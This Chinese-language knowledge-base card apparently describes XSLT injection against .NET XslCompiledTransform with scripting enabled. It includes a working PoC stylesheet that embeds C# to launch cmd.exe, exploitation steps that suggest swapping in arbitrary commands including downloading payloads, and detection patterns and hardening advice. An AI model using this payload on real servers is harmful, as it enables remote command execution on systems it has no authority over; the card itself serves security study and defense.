---
id: web-generic-xslt-injection-msxsl-script-csharp-embedded-rce
title: XSLT 注入 .NET msxsl:script 内嵌 C# 命令执行：EnableScript=true 时声明 urn:schemas-microsoft-com:xslt 脚本块，System.Diagnostics.Process 启动 cmd /c 并把输出回显到转换结果
type: scenario
domain: web
path: web/generic
technique: xslt-msxsl-script-csharp-embedded-rce
tags:
- xslt
- msxsl
- csharp
- dotnet
- rce
- injection
- script-block
- command-execution
- web
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1505
  verified_at: '2026-12-22T04:42:41+08:00'
  notes: 已对照原文核对：msxsl:script 内嵌 C# 经 System.Diagnostics.Process 执行 cmd 并回显、EnableScript 条件与原文一致；正文厂商名已匿名化，技术命名空间保留。
url: /docs/web/generic/web-generic-xslt-injection-msxsl-script-csharp-embedded-rce/
draft: false
kb_aliases:
- msxsl:script C# 命令执行
- XSLT 内嵌脚本 RCE
- XSLT 注入代码执行
- EnableScript XSLT RCE
- msxsl script Process.Start
- XSLT 服务端 RCE
---

## 一句话结论

当 .NET 应用用 `XslCompiledTransform` 执行攻击者可控的 XSLT 且 `XsltSettings.EnableScript=true`（或使用 `XsltSettings.TrustedXslt`）时，样式表可以声明 `xmlns:msxsl="urn:schemas-microsoft-com:xslt"` 与 `xmlns:user="urn:my-scripts"`，用 `<msxsl:script language="C#" implements-prefix="user">` 内嵌一段 C#（`System.Diagnostics.Process` 启动 `cmd.exe /c ...` 并读回标准输出），再在模板里 `<xsl:value-of select="user:execute()"/>` 调用——样式表编译执行时服务端即执行任意命令，输出随转换结果回显。

## 原理

- **msxsl:script 是 .NET System.Xml 的私有 XSLT 扩展**：`msxsl:script` 脚本块被随样式表一起编译，`implements-prefix` 把脚本里的 public 函数绑定到指定 XML 前缀（如 `user`），使其成为可在 XPath 表达式中调用的扩展函数。`language="C#"`（也可 VB）指定脚本语言。
- **开关在 `XsltSettings.EnableScript`**：`XslCompiledTransform.Load(XmlReader, XsltSettings, XmlResolver)` 中，`new XsltSettings()` 默认 `EnableScript=false`、`EnableDocumentFunction=false`；原文的可复现应用显式设置了 `vulnerableSettings.EnableScript = true;`（`XsltSettings.TrustedXslt` 等同启用）。启用后脚本块被编译进动态程序集并以应用进程身份运行。
- **脚本块即任意 .NET 代码**：C# 里 `new System.Diagnostics.Process()`、`StartInfo.FileName="C:\\windows\\system32\\cmd.exe"`、`Arguments="/c dir"`、`RedirectStandardOutput=true`、`UseShellExecute=false`，`Start/WaitForExit/ReadToEnd` 返回命令输出；模板中 `xsl:value-of select="user:execute()"` 把返回字符串写进结果。
- **为什么成立**：XSLT 不是「纯数据模板」，.NET 实现允许样式表携带可执行代码；只要应用把用户可控 XSLT 交给启用脚本的转换器，样式表作者就拿到了服务端代码执行能力（权限等同应用池账户）。
- **与禁用时的区别**：若 `EnableScript=false`，同样的脚本块会返回「已禁止使用脚本」类错误（可通过 `XsltSettings.EnableScript` 激活），此时需要换其它解析器/原语，而不是这条路径。

## 触发条件

- 目标用 .NET `XslCompiledTransform`（System.Xml）执行攻击者可控的 XSLT：允许上传样式表，或把用户输入拼接进 XSLT 文档。
- 目标以 `EnableScript=true`（或 `TrustedXslt`）加载样式表；原文可复现应用即为显式开启。
- 注入位置允许在 `xsl:stylesheet` 上声明扩展命名空间并在顶层放 `msxsl:script` 元素（若注入点在 `xsl:template` 内部，需先用 `xsl:include`/`xsl:import` 载入外部完整样式表，见关联卡）。
- 应用池账户有权限创建进程；`system-property('xsl:vendor')` 的返回值可确认命中该实现。

## 利用步骤

1. 确认 XSLT 注入点，先用 `system-property('xsl:vendor')`、`system-property('xsl:version')` 指纹识别引擎（.NET System.Xml 的 vendor 值为其厂商标识、version 为 `1.0`）。
2. 构造样式表：在 `xsl:stylesheet` 上声明 `xmlns:msxsl`、`xmlns:user`；在样式表顶层写 `<msxsl:script language="C#" implements-prefix="user"><![CDATA[ ... ]]></msxsl:script>`；模板中用 `user:execute()` 调用。
3. C# 中通过 `System.Diagnostics.Process` 启动 `cmd.exe /c dir` 等命令并返回输出；提交后从转换结果读取命令输出（原文返回了目录列表）。
4. 换成任意命令（`whoami`、下载并执行载荷等）；若返回脚本被禁止，说明 `EnableScript=false`，转入解析器枚举/其它原语路线（见关联卡）。

## PoC

原文的 XSLT 样式表载荷（命令输出随转换结果回显）：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
xmlns:msxsl="urn:schemas-microsoft-com:xslt"
xmlns:user="urn:my-scripts">

<msxsl:script language="C#" implements-prefix="user"><![CDATA[
public string execute(){
System.Diagnostics.Process proc = new System.Diagnostics.Process();
proc.StartInfo.FileName= "C:\\windows\\system32\\cmd.exe";
proc.StartInfo.RedirectStandardOutput = true;
proc.StartInfo.UseShellExecute = false;
proc.StartInfo.Arguments = "/c dir";
proc.Start();
proc.WaitForExit();
return proc.StandardOutput.ReadToEnd();
}
]]>
</msxsl:script>

  <xsl:template match="/fruits">
  --- BEGIN COMMAND OUTPUT ---
    <xsl:value-of select="user:execute()"/>
  --- END COMMAND OUTPUT ---
  </xsl:template>
</xsl:stylesheet>
```

结果等价于执行 `dir` 的目录列表输出。

## 变体与关联

- 同族但被拦下的情形：`EnableScript=false` 时 `msxsl:script` 报「已禁止使用脚本」，可枚举同一应用上的其它 XSLT 解析器（如 Saxon）改用 `unparsed-text()`/`clitype:`/`java:java.lang.Runtime` 继续 RCE，见 [[web-generic-xslt-injection-saxon-parser-enum-rce]]。
- 注入点位于模板中部、无法放顶层脚本块时：用 `</xsl:template><xsl:include href="..."/><xsl:template name="a">` 加载攻击者控制的完整外部样式表，把本卡的载荷放进外部文件，见 [[web-generic-xslt-include-import-mid-template-injection-bypass]]。
- 读文件/内网探测：[[web-generic-xxe-xslt-stylesheet-external-entity-file-read-port-scan]]、[[web-generic-xxe-xslt-document-function-file-read-ssrf-port-scan]]；同一注入面上的 Java Xalan 扩展函数 RCE 见 [[web-java-framework-wicket-cve-2024-36522-xslt-resourcestream-xalan-extension-rce]]。
- 区分：Windows 上 `wmic os get /FORMAT`、`.msc` 等利用的 MSXML `ms:script`（JScript/VBScript）是本地 LOLBIN 场景，见 [[pentest-initial-access-wmic-format-xsl-jscript]]；本卡是服务端 .NET System.Xml 的 `msxsl:script`（C#/VB），触发面与语法都不同。
- 边界：仅在 `EnableScript=true` 时成立，默认 `XsltSettings` 禁止脚本；若样式表被预编译（`XslCompiledTransform` 预编译产物由服务端生成）或输入被限制为数据 XML 而非样式表，则不成立。原文环境为 .NET Framework 的 System.Xml 实现，未给出受影响版本号。

## 检测与防御

- 检测：对 XSLT 输入匹配 `msxsl:script`、`urn:schemas-microsoft-com:xslt`、`implements-prefix`、`System.Diagnostics.Process` 等特征；监控 w3wp.exe 等 Web 进程派生 cmd.exe/powershell 的子进程创建；XSLT 编译错误中的脚本报错也提示被利用尝试。
- 防御：加载样式表使用 `XsltSettings.Default`（`EnableScript=false`、`EnableDocumentFunction=false`），严禁为不可信样式表开启 `TrustedXslt`；不接受用户提供的 XSLT，只接受数据 XML 并使用服务端固定样式表；对确需的模板做白名单与静态检查（拒绝 `msxsl:script` 与扩展命名空间）；最小权限运行应用池，限制子进程创建（AppLocker/WDAC）。
